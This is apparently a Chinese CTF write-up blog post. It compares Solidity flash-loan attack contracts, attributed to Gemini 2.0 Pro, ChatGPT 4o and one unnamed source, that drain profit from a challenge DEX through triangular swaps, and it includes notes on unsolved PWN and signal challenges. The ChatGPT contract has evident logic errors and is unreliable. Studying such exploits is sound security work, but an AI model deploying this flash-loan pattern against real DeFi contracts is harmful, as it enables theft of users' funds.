 _token1, 
address
 _token2, 
address
 _dex, 
address
 _profitReceiver) 
external
 override
 {

 token0 
=
 _token0;

 token1 
=
 _token1;

 token2 
=
 _token2;

 dex 
=
 _dex;

 profitReceiver 
=
 _profitReceiver;

 // 借入5000 USDT进行攻击

 uint256
 loanAmount 
=
 5000
 ether
;

 ISimpleDEX
(dex).
flashLoan
(loanAmount, token0);

 }

 function
 executeOperation
(
uint256
 amount
, 
address
 token
) 
external
 {

 require
(
msg.sender
 ==
 dex, 
"Unauthorized"
);

 require
(token 
==
 token0, 
"Invalid token"
);

 // 授权DEX使用借入的USDT

 IIERC20
(token0).
approve
(dex, amount);

 // 在池0中将USDT兑换为VNB

 ISimpleDEX
(dex).
swap
(
0
, amount, 
true
);

 // 在池1中将VNB兑换为WMB

 uint256
 vnbBalance 
=
 IIERC20
(token1).
balanceOf
(
address
(
this
));

 IIERC20
(token1).
approve
(dex, vnbBalance);

 ISimpleDEX
(dex).
swap
(
1
, vnbBalance, 
true
);

 // 在池2中将WMB兑换为USDT

 uint256
 wmbBalance 
=
 IIERC20
(token2).
balanceOf
(
address
(
this
));

 IIERC20
(token2).
approve
(dex, wmbBalance);

 ISimpleDEX
(dex).
swap
(
2
, wmbBalance, 
false
);

 // 将利润转给profitReceiver

 uint256
 currentBalance 
=
 IIERC20
(token0).
balanceOf
(
address
(
this
));

 require
(currentBalance 
>=
 amount, 
"无法偿还贷款"
);

 uint256
 profit 
=
 currentBalance 
-
 amount;

 IIERC20
(token0).
transfer
(profitReceiver, profit);

 // 授权DEX取回贷款

 IIERC20
(token0).
approve
(dex, amount);

 }

}
```

### Gemini 2.0 Pro 02-05

```
// SPDX-License-Identifier: MIT

pragma
 solidity
 ^0.8.0
;

interface
 IIERC20
 {

 function
 transfer
(
address
 to
, 
uint256
 value
) 
external
 returns
 (
bool
);

 function
 transferFrom
(
address
 from
, 
address
 to
, 
uint256
 value
) 
external
 returns
 (
bool
);

 function
 balanceOf
(
address
 owner
) 
external
 view
 returns
 (
uint256
);

 function
 approve
(
address
 spender
, 
uint256
 amount
) 
external
 returns
 (
bool
);

}

interface
 ISimpleDEX
 {

 function
 flashLoan
(
uint256
 amount
, 
address
 token
) 
external
;

 function
 swap
(
uint256
 ammIndex
, 
uint256
 amountIn
, 
bool
 isToken0
) 
external
;

 function
 getPrice
(
uint256
 ammIndex
) 
external
 view
 returns
 (
uint256
);

 function
 addLiquidity
(
uint256
 ammIndex
, 
uint256
 amount0
, 
uint256
 amount1
) 
external
;

 function
 removeLiquidity
(
uint256
 ammIndex
, 
uint256
 lpAmount
) 
external
;

}

interface
 IAttack
 {

 function
 attack
(
address
 _token0, 
address
 _token1, 
address
 _token2, 
address
 _dex, 
address
 _profitReceiver) 
external
;

}

contract
 AttackContract
 is
 IAttack
 {

 address
 public
 token0;

 address
 public
 token1;

 address
 public
 token2;

 address
 public
 dex;

 address
 public
 profitReceiver;

 uint256
 public
 loanAmount;

 function
 attack
(
address
 _token0, 
address
 _token1, 
address
 _token2, 
address
 _dex, 
address
 _profitReceiver)

 external

 {

 token0 
=
 _token0;

 token1 
=
 _token1;

 token2 
=
 _token2;

 dex 
=
 _dex;

 profitReceiver 
=
 _profitReceiver;

 loanAmount 
=
 IIERC20
(token0).
balanceOf
(dex); 
// Get the maximum loanable amount

 ISimpleDEX
(dex).
flashLoan
(loanAmount, token0);

 }

 function
 executeOperation
(
uint256
 amount
, 
address
 token
) 
external
{

 require
(
msg.sender
 ==
 dex, 
"Unauthorized"
);

 require
(token 
==
 token0, 
"Wrong token"
);

 require
(amount 
==
 loanAmount, 
"Wrong Amount"
);

 IIERC20
(token0).
approve
(dex, loanAmount);

 // 1. Swap USDT for VNB (ammIndex 0)

 ISimpleDEX
(dex).
swap
(
0
, amount, 
true
);

 // 2. Swap VNB for WMB (ammIndex 1)

 uint256
 vnbBalance 
=
 IIERC20
(token1).
balanceOf
(
address
(
this
));

 IIERC20
(token1).
approve
(dex, vnbBalance);

 ISimpleDEX
(dex).
swap
(
1
, vnbBalance, 
true
);

 // 3. Swap WMB for USDT (ammIndex 2)

 uint256
 wmbBalance 
=
 IIERC20
(token2).
balanceOf
(
address
(
this
));

 IIERC20
(token2).
approve
(dex, wmbBalance);

 ISimpleDEX
(dex).
swap
(
2
, wmbBalance, 
true
);

 // Transfer profit to profitReceiver

 uint256
 profit 
=
 IIERC20
(token0).
balanceOf
(
address
(
this
)) 
-
 amount;

 IIERC20
(token0).
transfer
(profitReceiver, profit);

 }

}
```

### ChatGPT 4o

```
// Attack.sol

// SPDX-License-Identifier: MIT

pragma
 solidity
 ^0.8.0
;

interface
 IIERC20
 {

 function
 transfer
(
address
 to
, 
uint256
 value
) 
external
 returns
 (
bool
);

 function
 transferFrom
(
address
 from
, 
address
 to
, 
uint256
 value
) 
external
 returns
 (
bool
);

 function
 balanceOf
(
address
 owner
) 
external
 view
 returns
 (
uint256
);

 function
 approve
(
address
 spender
, 
uint256
 amount
) 
external
 returns
 (
bool
);

}

interface
 ISimpleDEX
 {

 function
 flashLoan
(
uint256
 amount
, 
address
 token
) 
external
;

 function
 swap
(
uint256
 ammIndex
, 
uint256
 amountIn
, 
bool
 isToken0
) 
external
;

 function
 getPrice
(
uint256
 ammIndex
) 
external
 view
 returns
 (
uint256
);

 function
 addLiquidity
(
uint256
 ammIndex
, 
uint256
 amount0
, 
uint256
 amount1
) 
external
;

 function
 removeLiquidity
(
uint256
 ammIndex
, 
uint256
 lpAmount
) 
external
;

}

interface
 IAttack
 {

 function
 attack
(
address
 _token0, 
address
 _token1, 
address
 _token2, 
address
 _dex, 
address
 _profitReceiver) 
external
;

}

contract
 AttackContract
 is
 IAttack
 { 

 address
 token0;

 address
 token1;

 address
 token2;

 address
 dex;

 address
 profitReceiver;

 uint256
 flashLoanAmount 
=
 1000
 ether
; 
// Flash loan amount (adjustable)

 function
 attack
(
address
 _token0, 
address
 _token1, 
address
 _token2, 
address
 _dex, 
address
 _profitReceiver)

 external

 {

 token0 
=
 _token0;

 token1 
=
 _token1;

 token2 
=
 _token2;

 dex 
=
 _dex;

 profitReceiver 
=
 _profitReceiver;

 // Step 1: Flash loan from SimpleDEX (borrow USDT)

 ISimpleDEX
(dex).
flashLoan
(flashLoanAmount, token0); 
// Borrow 1000 USDT

 }

 // This function is called by the SimpleDEX during flash loan callback

 function
 executeOperation
(
uint256
 amount
, 
address
 token
) 
external
 {

 require
(
msg.sender
 ==
 dex, 
"Unauthorized"
);

 // Step 2: Perform triangular arbitrage

 // 1. Swap USDT (token0) to VNB (token1)

 uint256
 price0 
=
 ISimpleDEX
(dex).
getPrice
(
0
); 
// Get price of USDT -> VNB

 uint256
 amountOut1 
=
 (flashLoanAmount 
*
 price0) 
/
 1e18
; 
// Amount of VNB received

 ISimpleDEX
(dex).
swap
(
0
, flashLoanAmount, 
true
); 
// Swap USDT to VNB

 // 2. Swap VNB (token1) to WMB (token2)

 uint256
 price1 
=
 ISimpleDEX
(dex).
getPrice
(
1
); 
// Get price of VNB -> WMB

 uint256
 amountOut2 
=
 (amountOut1 
*
 price1) 
/
 1e18
; 
// Amount of WMB received

 ISimpleDEX
(dex).
swap
(
1
, amountOut1, 
true
); 
// Swap VNB to WMB

 // 3. Swap WMB (token2) to USDT (token0)

 uint256
 price2 
=
 ISimpleDEX
(dex).
getPrice
(
2
); 
// Get price of WMB -> USDT

 uint256
 amountOut3 
=
 (amountOut2 
*
 price2) 
/
 1e18
; 
// Amount of USDT received

 ISimpleDEX
(dex).
swap
(
2
, amountOut2, 
false
); 
// Swap WMB to USDT

 // Step 3: Repay the flash loan

 require
(
IIERC20
(token).
balanceOf
(
address
(
this
)) 
>=
 amount, 
"Insufficient funds to repay loan"
);

 IIERC20
(token).
transfer
(
msg.sender
, amount); 
// Repay the flash loan

 // Step 4: Check if profit was made

 uint256
 profit 
=
 IIERC20
(token).
balanceOf
(profitReceiver);

 require
(profit 
>
 flashLoanAmount, 
"No profit made"
); 
// Ensure profit was made

 }

}
```

## [PWN] FileSys（未出）

You only have one chance to edit

You only have one chance to edit

题目给了一个 bzImage 、一个 rootfs.cpio 、一个 boot.sh ，用qemu启动试试

```
qemu-system-x86_64
 \

 -kernel
 bzImage
 \

 -initrd
 rootfs.cpio
 \

 -append
 "root=/dev/ram console=ttyS0"
 \

 -nographic
 \

 -m
 512M
```

启动确实是成功了，但我不知道要干嘛啊 =-= 题目说要edit我也不知道改啥

反倒是在用winhex翻文件的时候，在根目录有 flag.txt 写着 VNCTF{inkey}

## [MISC] ezSignal（未出）

你也热爱信号吗？ 本题附件下载地址： 下载链接

你也热爱信号吗？

本题附件下载地址： 下载链接

本题附件下载地址： 下载链接

题目给了一个压缩包，解压出来一张图，binwalk出来另一个压缩包，里面是flag.txt（180+ MB），里面看不懂啊~

图片的描述里面，照相机序列号有 key：VN2025CTF （下图是旧附件flag.txt）

后面说这题有问题，附件更新了，新附件337MB（之前那个才几MB），新附件把flag分成两部分了

```
DECIMAL HEXADECIMAL DESCRIPTION

--------------------------------------------------------------------------------

0 0x0 PNG image, 500 x 500, 8-bit/color RGB, non-interlaced

91 0x5B Zlib compressed data, compressed

6026 0x178A Zip archive data, at least v2.0 to extract, compressed size: 176354316, uncompressed size: 194462208, name: flag1.txt

176360381 0xA830BBD Zip archive data, at least v2.0 to extract, compressed size: 177965008, uncompressed size: 194462208, name: flag2.txt

354325610 0x151E946A End of Zip archive, footer length: 22
```

题目给了提示

请仔细研究题目附件压缩包的文件结构

GRC流程图是 窄带FM调制+XOR

然而还是做不出来

## Comments

留下你的见解与看法吧🎉
